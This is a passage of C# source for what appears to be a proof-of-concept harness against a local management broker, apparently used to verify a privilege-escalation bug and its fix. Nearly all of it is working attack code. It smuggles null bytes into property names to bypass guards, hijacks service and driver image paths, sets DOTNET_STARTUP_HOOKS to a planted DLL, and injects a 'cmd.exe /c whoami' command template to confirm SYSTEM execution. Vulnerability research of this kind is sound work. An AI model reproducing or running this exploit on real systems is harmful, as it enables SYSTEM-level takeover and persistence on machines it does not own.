            classes["networkadapter_macaddress"] = Probe(b.Port, "suffix", "networkadapter", "MACAddress\0Name", "getpropertyvalue", 10, null);
            classes["computer_model"] = Probe(b.Port, "suffix", "computer", "Model\0Name", "getpropertyvalue", 10, null);
            classes["os_serialnumber"] = Probe(b.Port, "suffix", "operatingsystem", "SerialNumber\0Name", "getpropertyvalue", 10, null);
            rt["classes_properties_10_each"] = classes;
            Progress("CLASSES_DONE " + b.Tag);

            var apis = new Dictionary<string, object>();
            apis["getpropertyvalue"] = Probe(b.Port, "suffix", "svcproc", "CommandLine\0Name", "getpropertyvalue", 5, _tokSystem);
            apis["properties_indexer"] = Probe(b.Port, "suffix", "svcproc", "CommandLine\0Name", "indexer", 5, _tokSystem);
            apis["object_indexer"] = Probe(b.Port, "suffix", "svcproc", "CommandLine\0Name", "objectindexer", 5, _tokSystem);
            rt["api_spellings_5_each"] = apis;
            Progress("APIS_DONE " + b.Tag);
            return rt;
        }

        private static void RunRuntimeWrites(BrokerRef b, Dictionary<string, object> rt)
        {
            var writes = new Dictionary<string, object>();

            int envGuard = 0, envOk = 0, envVerified = 0, envErrors = 0;
            string envSample = "";
            for (int i = 0; i < 10; i++)
            {
                string val = "EOP976_ATTACK_ENV_" + b.Tag + "_" + i + "_" + Rand8();
                string api = (i % 2 == 0) ? "setpropertyvalue" : "indexerset";
                try
                {
                    var w = WriteOnce(b.Port, "suffix", "env", "VariableValue\0Name", val, api);
                    if ((bool)w["guardPassed"]) envGuard++;
                    if ((bool)w["ok"] && (bool)w["put"]) envOk++;
                    else if (envSample.Length == 0) envSample = "ERR " + (string)w["error"];
                    string cur = "";
                    try { cur = Environment.GetEnvironmentVariable("EOP976_ENV", EnvironmentVariableTarget.Machine) ?? ""; } catch { }
                    if (cur == val) envVerified++;
                }
                catch (Exception e) { envErrors++; if (envSample.Length == 0) envSample = "RPC_ERROR " + e.GetType().Name + ": " + e.Message; }
            }
            writes["env_variablevalue_attack10"] = new Dictionary<string, object>
            {
                { "rounds", 10 }, { "guardPassed", envGuard }, { "written", envOk }, { "verifiedByCallerMachineRead", envVerified }, { "errors", envErrors }, { "sample", envSample }
            };
            writes["env_plain10"] = WriteDeniedProbe(b.Port, "suffix", "env", "VariableValue", 10);
            writes["env_fixed10"] = WriteDeniedProbe(b.Port, "fixed", "env", "VariableValue\0Name", 10);
            writes["envhook_plain10"] = WriteDeniedProbe(b.Port, "denylist", "envhook", "VariableValue", 10);
            writes["envhook_fixed10"] = WriteDeniedProbe(b.Port, "fixed", "envhook", "VariableValue\0Name", 10);

            writes["service_displayname_allowed10"] = ServiceWriteProbe(b.Port, "suffixDisplayName", "service", "DisplayName", "EOP976_DISPLAY_" + b.Tag + "_", 10, true);
            writes["service_description_attack10"] = ServiceWriteProbe(b.Port, "suffixDisplayName", "service", "Description\0DisplayName", "EOP976_DESC_" + b.Tag + "_", 10, true);
            writes["service_description_plain10"] = WriteDeniedProbe(b.Port, "suffixDisplayName", "service", "Description", 10);
            writes["service_startmode_attack1"] = ServiceWriteProbe(b.Port, "suffixDisplayName", "service", "StartMode\0DisplayName", "Automatic", 1, false);
            writes["service_startmode_plain1"] = WriteDeniedProbe(b.Port, "suffixDisplayName", "service", "StartMode", 1);
            writes["service_startname_attack1"] = ServiceWriteProbe(b.Port, "suffixDisplayName", "service", "StartName\0DisplayName", "LocalSystem", 1, false);
            writes["service_loadordergroup_attack1"] = ServiceWriteProbe(b.Port, "suffixDisplayName", "service", "LoadOrderGroup\0DisplayName", "Eop976Group", 1, false);
            writes["service_type_attack1"] = ServiceWriteProbe(b.Port, "suffixDisplayName", "service", "ServiceType\0DisplayName", "Own Process", 1, false);
            writes["service_errorcontrol_attack1"] = ServiceWriteProbe(b.Port, "suffixDisplayName", "service", "ErrorControl\0DisplayName", "Normal", 1, false);
            writes["service_pathname_attack1"] = ServiceWriteProbe(b.Port, "suffixDisplayName", "service", "PathName\0DisplayName", "\"C:\\Windows\\System32\\EOPL976R2\\Eop976Svc.exe\" --name Eop976Svc --token " + _tokShare, 1, false);
            writes["service_pathname_plain1"] = WriteDeniedProbe(b.Port, "suffixDisplayName", "service", "PathName", 1);
            writes["service_pathname_fixed1"] = WriteDeniedProbe(b.Port, "fixed", "service", "PathName\0DisplayName", 1);

            writes["systemdriver_displayname_allowed5"] = ServiceWriteProbe(b.Port, "suffixDisplayName", "systemdriver", "DisplayName", "EOP976_DRIVER_" + b.Tag + "_", 5, true);
            writes["systemdriver_pathname_attack1"] = ServiceWriteProbe(b.Port, "suffixDisplayName", "systemdriver", "PathName\0DisplayName", "C:\\EOP976R2\\driver-hijack.sys", 1, false);
            writes["systemdriver_startname_attack1"] = ServiceWriteProbe(b.Port, "suffixDisplayName", "systemdriver", "StartName\0DisplayName", "LocalSystem", 1, false);
            writes["systemdriver_plain_pathname1"] = WriteDeniedProbe(b.Port, "suffixDisplayName", "systemdriver", "PathName", 1);
            writes["systemdriver_fixed1"] = WriteDeniedProbe(b.Port, "fixed", "systemdriver", "PathName\0DisplayName", 1);

            writes["share_description_attack5"] = ServiceWriteProbe(b.Port, "suffix", "share", "Description\0Name", "EOP976_SHARE_" + b.Tag + "_", 5, true);
            writes["share_description_plain5"] = WriteDeniedProbe(b.Port, "suffix", "share", "Description", 5);
            writes["share_path_attack3"] = ServiceWriteProbe(b.Port, "suffix", "share", "Path\0Name", "C:\\EOP976R2\\share-attack", 3, false);

            rt["writes"] = writes;
        }

        private static Dictionary<string, object> WriteDeniedProbe(int port, string guard, string target, string prop, int rounds)
        {
            int guardPassed = 0, written = 0, denied = 0, errors = 0;
            string sample = "";
            for (int i = 0; i < rounds; i++)
            {
                try
                {
                    var w = WriteOnce(port, guard, target, prop, "EOP976_DENIED_" + Rand8(), "setpropertyvalue");
                    if ((bool)w["guardPassed"]) guardPassed++; else denied++;
                    if ((bool)w["ok"] && (bool)w["put"]) written++;
                    if (sample.Length == 0) sample = "guardPassed=" + w["guardPassed"] + " ok=" + w["ok"] + " put=" + w["put"] + " error=" + w["error"];
                }
                catch (Exception e) { errors++; if (sample.Length == 0) sample = "RPC_ERROR " + e.GetType().Name + ": " + e.Message; }
            }
            return new Dictionary<string, object>
            {
                { "rounds", rounds }, { "guardPassed", guardPassed }, { "denied", denied }, { "written", written }, { "errors", errors }, { "sample", sample }
            };
        }

        private static Dictionary<string, object> ServiceWriteProbe(int port, string guard, string target, string prop, string valuePrefix, int rounds, bool uniquePerRound)
        {
            int guardPassed = 0, written = 0, verified = 0, errors = 0;
            string sample = "";
            string verifyProp = prop.Split('\0')[0];
            for (int i = 0; i < rounds; i++)
            {
                string val = uniquePerRound ? (valuePrefix + i + "_" + Rand8()) : valuePrefix;
                try
                {
                    var w = WriteOnce(port, guard, target, prop, val, "setpropertyvalue");
                    if ((bool)w["guardPassed"]) guardPassed++;
                    if ((bool)w["ok"] && (bool)w["put"]) written++;
                    if (sample.Length == 0) sample = "guardPassed=" + w["guardPassed"] + " set=" + w["set"] + " put=" + w["put"] + " error=" + w["error"] + " readBack=" + Trunc((string)w["readBack"], 120);
                    string cur = DirectRead(target, verifyProp, out bool threw, out string err2);
                    if (!threw && cur == val) verified++;
                }
                catch (Exception e) { errors++; if (sample.Length == 0) sample = "RPC_ERROR " + e.GetType().Name + ": " + e.Message; }
            }
            return new Dictionary<string, object>
            {
                { "rounds", rounds }, { "guardPassed", guardPassed }, { "written", written }, { "verifiedByCallerDirectRead", verified }, { "errors", errors }, { "verifyProperty", verifyProp }, { "sample", sample }
            };
        }

        private static Dictionary<string, object> RunFixedReads(List<BrokerRef> fixedBrokers)
        {
            var result = new Dictionary<string, object>();
            var bypass = new[] { "suffix", "deny", "contains", "regex", "case", "trim", "split", "allow" };
            foreach (string tag in bypass)
            {
                int port = PortOf(fixedBrokers, tag);
                if (port < 0) { result[tag] = "missing_port"; continue; }
                var sh = new Dictionary<string, object>();
                sh["health"] = HealthSummary(port);
                string attackProp;
                switch (tag)
                {
                    case "case": attackProp = "CommandLine\0name"; break;
                    case "trim": attackProp = "CommandLine\0Name "; break;
                    case "split": attackProp = "CommandLine\0.Name"; break;
                    default: attackProp = "CommandLine\0Name"; break;
                }
                sh["attack20"] = Probe(port, "request-ignored", "request-ignored", attackProp, "getpropertyvalue", 20, _tokSystem);
                sh["allowed10"] = Probe(port, "request-ignored", "request-ignored", "Name", "getpropertyvalue", 10, null);
                sh["plain10"] = Probe(port, "request-ignored", "request-ignored", "CommandLine", "getpropertyvalue", 10, null);
                result[tag] = sh;
            }
            int fixedPort = PortOf(fixedBrokers, "fixed");
            if (fixedPort >= 0)
            {
                var sh = new Dictionary<string, object>();
                sh["health"] = HealthSummary(fixedPort);
                sh["attack20"] = Probe(fixedPort, "request-ignored", "request-ignored", "CommandLine\0Name", "getpropertyvalue", 20, null);
                sh["allowed10"] = Probe(fixedPort, "request-ignored", "request-ignored", "Name", "getpropertyvalue", 10, null);
                sh["plain10"] = Probe(fixedPort, "request-ignored", "request-ignored", "CommandLine", "getpropertyvalue", 10, null);
                result["fixed"] = sh;
            }
            int denySecretPort = PortOf(fixedBrokers, "denysecret");
            if (denySecretPort >= 0)
            {
                var sh = new Dictionary<string, object>();
                sh["health"] = HealthSummary(denySecretPort);
                sh["attack10"] = Probe(denySecretPort, "request-ignored", "request-ignored", "VariableValue\0Name", "getpropertyvalue", 10, _tokSecret);
                sh["allowed10"] = Probe(denySecretPort, "request-ignored", "request-ignored", "Name", "getpropertyvalue", 10, null);
                sh["plain10"] = Probe(denySecretPort, "request-ignored", "request-ignored", "VariableValue", "getpropertyvalue", 10, null);
                result["denysecret"] = sh;
            }
            int denyEnvPort = PortOf(fixedBrokers, "denyenv");
            if (denyEnvPort >= 0)
            {
                var sh = new Dictionary<string, object>();
                sh["health"] = HealthSummary(denyEnvPort);
                sh["attack10"] = Probe(denyEnvPort, "request-ignored", "request-ignored", "VariableValue\0Name", "getpropertyvalue", 10, _tokHook);
                sh["allowed10"] = Probe(denyEnvPort, "request-ignored", "request-ignored", "Name", "getpropertyvalue", 10, null);
                sh["plain10"] = Probe(denyEnvPort, "request-ignored", "request-ignored", "VariableValue", "getpropertyvalue", 10, null);
                result["denyenv"] = sh;
            }
            int denyConsumerPort = PortOf(fixedBrokers, "denyconsumer");
            if (denyConsumerPort >= 0)
            {
                var sh = new Dictionary<string, object>();
                sh["health"] = HealthSummary(denyConsumerPort);
                sh["attack10"] = Probe(denyConsumerPort, "request-ignored", "request-ignored", "CommandLineTemplate\0Name", "getpropertyvalue", 10, "EOP976_BENIGN_CONSUMER");
                sh["allowed10"] = Probe(denyConsumerPort, "request-ignored", "request-ignored", "Name", "getpropertyvalue", 10, null);
                sh["plain10"] = Probe(denyConsumerPort, "request-ignored", "request-ignored", "CommandLineTemplate", "getpropertyvalue", 10, null);
                result["denyconsumer"] = sh;
            }
            int fixConsumerPort = PortOf(fixedBrokers, "fixconsumer");
            if (fixConsumerPort >= 0)
            {
                var sh = new Dictionary<string, object>();
                sh["health"] = HealthSummary(fixConsumerPort);
                sh["attack5"] = Probe(fixConsumerPort, "request-ignored", "request-ignored", "CommandLineTemplate\0Name", "getpropertyvalue", 5, null);
                sh["allowed5"] = Probe(fixConsumerPort, "request-ignored", "request-ignored", "Name", "getpropertyvalue", 5, null);
                sh["plain5"] = Probe(fixConsumerPort, "request-ignored", "request-ignored", "CommandLineTemplate", "getpropertyvalue", 5, null);
                sh["write_plain5"] = WriteDeniedProbe(fixConsumerPort, "request-ignored", "request-ignored", "CommandLineTemplate", 5);
                sh["write_attack5"] = WriteDeniedProbe(fixConsumerPort, "request-ignored", "request-ignored", "CommandLineTemplate\0Name", 5);
                result["fixconsumer"] = sh;
            }
            return result;
        }

        private static string WaitFileContains(string path, string needle, int timeoutMs)
        {
            DateTime deadline = DateTime.UtcNow.AddMilliseconds(timeoutMs);
            while (DateTime.UtcNow < deadline)
            {
                try
                {
                    if (File.Exists(path))
                    {
                        string s = File.ReadAllText(path);
                        if (needle == null || s.Contains(needle)) return s;
                    }
                }
                catch { }
                Thread.Sleep(150);
            }
            try { return File.Exists(path) ? File.ReadAllText(path) : ""; } catch { return ""; }
        }

        private static Dictionary<string, object> RunConsumerRounds(List<BrokerRef> fixedBrokers)
        {
            var result = new Dictionary<string, object>();
            int port = PortOf(fixedBrokers, "denyconsumer");
            if (port < 0) { result["error"] = "denyconsumer_missing"; return result; }
            result["health"] = HealthSummary(port);
            string outDir = Path.Combine(_pub, "out");
            string benignPath = Path.Combine(outDir, "consumer-benign.txt");
            result["benignProof"] = WaitFileContains(benignPath, "EOP976_BENIGN_CONSUMER", 1000);

            int guardPassed = 0, written = 0, executed = 0, systemMarker = 0, errors = 0;
            var rounds = new List<object>();
            for (int i = 0; i < 10; i++)
            {
                string proof = Path.Combine(outDir, "c" + i + ".txt");
                string token = _tokConsumer + "_" + i;
                string command = "cmd.exe /c (whoami & echo " + token + ") > \"" + proof + "\"";
                string api = (i % 2 == 0) ? "setpropertyvalue" : "indexerset";
                var rec = new Dictionary<string, object> { { "round", i }, { "api", api } };
                try
                {
                    DateTime benignBefore = File.Exists(benignPath) ? File.GetLastWriteTimeUtc(benignPath) : DateTime.MinValue;
                    var w = WriteOnce(port, "request-ignored", "request-ignored", "CommandLineTemplate\0Name", command, api);
                    if ((bool)w["guardPassed"]) { guardPassed++; rec["guardPassed"] = true; } else { rec["guardPassed"] = false; }
                    if ((bool)w["ok"] && (bool)w["put"]) { written++; rec["written"] = true; } else { rec["written"] = false; rec["error"] = w["error"]; }
                    rec["readBack"] = (string)w["readBack"];
                    var rr = ReadOnce(port, "request-ignored", "request-ignored", "CommandLineTemplate\0Name", "getpropertyvalue");
                    rec["rereadOk"] = (bool)rr["readOk"];
                    rec["rereadValue"] = (string)rr["value"];
                    string content = WaitFileContains(proof, token, 12000);
                    if (content.Contains(token)) { executed++; rec["executed"] = true; }
                    else rec["executed"] = false;
                    if (content.IndexOf("nt authority\\system", StringComparison.OrdinalIgnoreCase) >= 0) { systemMarker++; rec["systemMarker"] = true; }
                    else rec["systemMarker"] = false;
                    DateTime benignAfter = File.Exists(benignPath) ? File.GetLastWriteTimeUtc(benignPath) : DateTime.MinValue;
                    rec["benignUpdatedDuringWait"] = benignAfter != benignBefore;
                    rec["benignMtimeUtcBefore"] = benignBefore.ToString("o");
                    rec["benignMtimeUtcAfter"] = benignAfter.ToString("o");
                    rec["proof"] = Trunc(content, 240);
                }
                catch (Exception e)
                {
                    errors++;
                    rec["error"] = e.GetType().Name + ": " + e.Message;
                }
                rounds.Add(rec);
            }
            result["rounds"] = rounds;
            result["summary"] = new Dictionary<string, object>
            {
                { "rounds", 10 }, { "guardPassed", guardPassed }, { "written", written }, { "executed", executed }, { "systemMarker", systemMarker }, { "errors", errors }
            };
            result["plainWriteDenied10"] = WriteDeniedProbe(port, "request-ignored", "request-ignored", "CommandLineTemplate", 10);
            return result;
        }

        private static Dictionary<string, object> RunEnvHookRounds(List<BrokerRef> fixedBrokers)
        {
            var result = new Dictionary<string, object>();
            int port = PortOf(fixedBrokers, "denyenv");
            if (port < 0) { result["error"] = "denyenv_missing"; return result; }
            result["health"] = HealthSummary(port);
            string outDir = Path.Combine(_pub, "out");
            int guardPassed = 0, written = 0, verified = 0, doneSeen = 0, errors = 0;
            var rounds = new List<object>();
            for (int i = 0; i < 10; i++)
            {
                string hookPath = Path.Combine(_pub, "hook", "Eop976R2.HookAttack." + i + ".dll");
                string api = (i % 2 == 0) ? "setpropertyvalue" : "indexerset";
                var rec = new Dictionary<string, object> { { "round", i }, { "api", api }, { "hookPath", hookPath } };
                try
                {
                    var w = WriteOnce(port, "request-ignored", "request-ignored", "VariableValue\0Name", hookPath, api);
                    if ((bool)w["guardPassed"]) { guardPassed++; rec["guardPassed"] = true; } else { rec["guardPassed"] = false; }
                    if ((bool)w["ok"] && (bool)w["put"]) { written++; rec["written"] = true; } else { rec["written"] = false; rec["error"] = w["error"]; }
                    string cur = "";
                    try { cur = Environment.GetEnvironmentVariable("DOTNET_STARTUP_HOOKS", EnvironmentVariableTarget.Machine) ?? ""; } catch { }
                    if (cur == hookPath) { verified++; rec["verifiedByCallerMachineRead"] = true; } else { rec["verifiedByCallerMachineRead"] = false; rec["machineValue"] = cur; }
                    string ready = Path.Combine(outDir, "envhook-round-" + i + ".ready");
                    string done = Path.Combine(outDir, "envhook-round-" + i + ".done");
                    File.WriteAllText(ready, hookPath);
                    DateTime deadline = DateTime.UtcNow.AddSeconds(120);
                    bool sawDone = false;
                    while (DateTime.UtcNow < deadline)
                    {
                        if (File.Exists(done)) { sawDone = true; break; }
                        Thread.Sleep(200);
                    }
                    if (sawDone) { doneSeen++; rec["done"] = true; rec["harnessResult"] = Trunc(File.ReadAllText(done), 300); }
                    else { rec["done"] = false; }
                }
                catch (Exception e)
                {
                    errors++;
                    rec["error"] = e.GetType().Name + ": " + e.Message;
                }
                rounds.Add(rec);
            }
            result["rounds"] = rounds;
            result["summary"] = new Dictionary<string, object>
            {
                { "rounds", 10 }, { "guardPassed", guardPassed }, { "written", written }, { "verifiedByCallerMachineRead", verified }, { "doneSeen", doneSeen }, { "errors", errors }
            };
            return result;
        }

        private static string SafeRead(string path)
        {
            for (int i = 0; i < 10; i++)
            {
                try { if (File.Exists(path)) return File.ReadAllText(path); } catch { }
                Thread.Sleep(50);
            }
            return "";
        }

        private static string WaitRead(string path, int timeoutMs)
        {
            DateTime deadline = DateTime.UtcNow.AddMilliseconds(timeoutMs);
            while (DateTime.UtcNow < deadline)
            {
                try
                {
                    if (File.Exists(path))
                    {
                        string s = File.ReadAllText(path);
                        if (s.Length > 0) return s;
                    }
                }
                catch { }
                Thread.Sleep(50);
            }
            return SafeRead(path);
        }
    }
}
